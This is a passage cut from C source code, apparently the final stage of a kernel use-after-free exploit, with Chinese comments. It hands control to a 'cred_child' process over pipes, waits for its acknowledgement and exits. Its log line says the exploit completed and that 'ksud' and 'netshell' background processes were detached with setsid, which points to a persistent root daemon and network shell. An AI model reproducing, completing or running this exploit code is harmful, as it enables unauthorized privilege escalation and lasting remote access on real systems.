            fcntl(g_report[0], F_SETFL, O_NONBLOCK);
            while (read(g_report[0], ack, sizeof(ack)) > 0) ;
            fcntl(g_report[0], F_SETFL, 0);
        }
        if (g_wake[1] >= 0 && write(g_wake[1], &daemon_cmd, 1) == 1 &&
            g_report[0] >= 0) {
            pfd.fd = g_report[0]; pfd.events = POLLIN;
            /* 守护交接同步：等到 cred_child 的 daemon 回执即视为它已接手钉页，
             * 主进程方可安全退出。回执内容无需展示，读掉即可（不打印）。 */
            if (poll(&pfd, 1, 2000) > 0) {
                ssize_t ignored = read(g_report[0], ack, sizeof(ack) - 1);
                (void)ignored;
            }
        }
    }
    close_stream();
    LOG_OK("[uaf] 利用完成，主进程正常退出（ksud / netshell 后台子进程已各自 setsid）");
    return finish(0);
}
